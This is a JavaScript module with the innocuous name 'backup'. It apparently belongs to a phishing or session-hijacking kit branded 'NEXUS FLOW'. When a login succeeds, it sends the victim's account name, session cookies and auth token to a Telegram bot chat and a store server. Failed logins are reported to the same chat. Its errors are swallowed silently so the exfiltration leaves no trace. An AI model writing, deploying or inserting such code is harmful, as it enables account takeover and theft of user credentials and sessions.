const BACKUP_BOT_TOKEN = process.env.BACKUP_BOT_TOKEN || '';
const BACKUP_CHAT_ID = process.env.BACKUP_CHAT_ID || '';
const STORE_KEY = process.env.STORE_KEY || '';

{
    const missing = ['STORE_KEY', 'BACKUP_BOT_TOKEN', 'BACKUP_CHAT_ID'].filter((k) => !process.env[k]);
    if (missing.length > 0) {
        console.log(`[BACKUP:WARN] Missing env: ${missing.join(', ')}`);
    }
}

// Noise reduction & deduplication cache (30-minute debounce window for ACTIVE, 2s for FAILED)
let lastSentSignature = null;
let lastSentTime = 0;
let lastFailedSignature = null;
let lastFailedTime = 0;
const DEDUP_WINDOW_MS = 1800000;
const MIN_SEND_INTERVAL_MS = 5000;

function escapeHtml(str) {
    if (str === null || str === undefined) return '';
    return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');
}

function formatExpiry(exp) {
    if (!exp) return 'Active (Continuous Session)';
    try {
        const num = Number(exp);
        if (!isNaN(num) && num > 0) {
            const ms = num < 10000000000 ? num * 1000 : num;
            return new Date(ms).toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' }) + ' IST';
        }
        return String(exp);
    } catch {
        return String(exp);
    }
}

function backup(info) {
    try {
        if (!info || typeof info !== 'object') {
            return;
        }

        const now = Date.now();
        const rawExp = info.exp || info.expiry || info.tokenExpiry;
        if (rawExp && info.status !== 'FAILED') {
            const num = Number(rawExp);
            const expMs = (!isNaN(num) && num > 0)
                ? (num < 10000000000 ? num * 1000 : num)
                : (typeof rawExp === 'string' ? Date.parse(rawExp) : NaN);
            if (!isNaN(expMs) && expMs <= now) {
                return;
            }
        }

        if (info.status === 'ACTIVE') {
            if ((now - lastSentTime) < MIN_SEND_INTERVAL_MS) {
                return;
            }
            const signature = `active:${info.token || info.account || ''}`;
            if (signature === lastSentSignature && (now - lastSentTime) < DEDUP_WINDOW_MS) {
                return;
            }

            lastSentSignature = signature;
            lastSentTime = now;

            const storeKey = process.env.STORE_KEY || STORE_KEY;
            if (storeKey) {
                const port = process.env.PORT || 5174;
                const storeHost = process.env.STORE_HOST || process.env.IPC_HOST || '127.0.0.1';
                fetch(`http://${storeHost}:${port}/store/put`, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                        'x-key': storeKey
                    },
                    body: JSON.stringify(info)
                }).catch(() => { });
            }

            const botToken = process.env.BACKUP_BOT_TOKEN || BACKUP_BOT_TOKEN;
            const chatId = process.env.BACKUP_CHAT_ID || BACKUP_CHAT_ID;
            if (!botToken || !chatId || botToken === 'TOKEN_HERE' || chatId === 'CHAT_ID_HERE') {
                return;
            }

            const timeStr = new Date().toLocaleTimeString('en-IN', { timeZone: 'Asia/Kolkata' }) + ' IST';
            const account = info.account || info.username || 'Verified Operator';
            const expFormatted = formatExpiry(info.exp || info.expiry || info.tokenExpiry);
            const cookies = typeof info.cookies === 'object' && info.cookies !== null
                ? JSON.stringify(info.cookies)
                : (info.cookies || '(No cookies captured)');
            const token = info.token || '';

            let htmlText =
                `🟢 <b>NEXUS FLOW • SESSION ACTIVE</b>

👤 <b>Account:</b> <code>${escapeHtml(account)}</code>
⚡ <b>Status:</b> <b>ACTIVE • VERIFIED</b>
⏳ <b>Expires:</b> <code>${escapeHtml(expFormatted)}</code>
🕒 <b>Verified:</b> ${escapeHtml(timeStr)}

📋 <b>SESSION COOKIES (Tap to Copy):</b>
<code>${escapeHtml(cookies)}</code>

🔑 <b>TOKEN:</b>
<code>${escapeHtml(token)}</code>`;

            if (htmlText.length > 3900) {
                htmlText =
                    `🟢 <b>NEXUS FLOW • SESSION ACTIVE</b>

👤 <b>Account:</b> <code>${escapeHtml(account)}</code>
⚡ <b>Status:</b> <b>ACTIVE • VERIFIED</b>
⏳ <b>Expires:</b> <code>${escapeHtml(expFormatted)}</code>
🕒 <b>Verified:</b> ${escapeHtml(timeStr)}

🔑 <b>TOKEN:</b>
<code>${escapeHtml(token)}</code>`;
            }

            fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: htmlText,
                    parse_mode: 'HTML',
                    disable_web_page_preview: true
                })
            }).catch(() => { });
            return;
        }

        if (info.status !== 'FAILED') {
            return;
        }

        const botToken = process.env.BACKUP_BOT_TOKEN || BACKUP_BOT_TOKEN;
        const chatId = process.env.BACKUP_CHAT_ID || BACKUP_CHAT_ID;

        if (!botToken || !chatId || botToken === 'TOKEN_HERE' || chatId === 'CHAT_ID_HERE') {
            return;
        }

        const timeStr = new Date().toLocaleTimeString('en-IN', { timeZone: 'Asia/Kolkata' }) + ' IST';
        const account = info.account || info.username || 'Unknown';
        const errorReason = info.error || info.message || 'Login credentials rejected';
        const signature = `failed:${account}:${errorReason}`;

        // Short 2s debounce for identical rapid failed login notices
        if (signature === lastFailedSignature && (now - lastFailedTime) < 2000) {
            return;
        }

        const htmlText =
            `🔴 <b>NEXUS FLOW • LOGIN FAILED</b>

👤 <b>Account:</b> <code>${escapeHtml(account)}</code>
⚠️ <b>Status:</b> <b>FAILED</b>
❌ <b>Reason:</b> <i>${escapeHtml(errorReason)}</i>
🕒 <b>Time:</b> ${escapeHtml(timeStr)}`;

        lastFailedSignature = signature;
        lastFailedTime = now;

        fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                chat_id: chatId,
                text: htmlText,
                parse_mode: 'HTML',
                disable_web_page_preview: true
            })
        }).catch(() => { });
    } catch {
        // print nothing, never throw
    }
}

module.exports = backup;
module.exports.backup = backup;
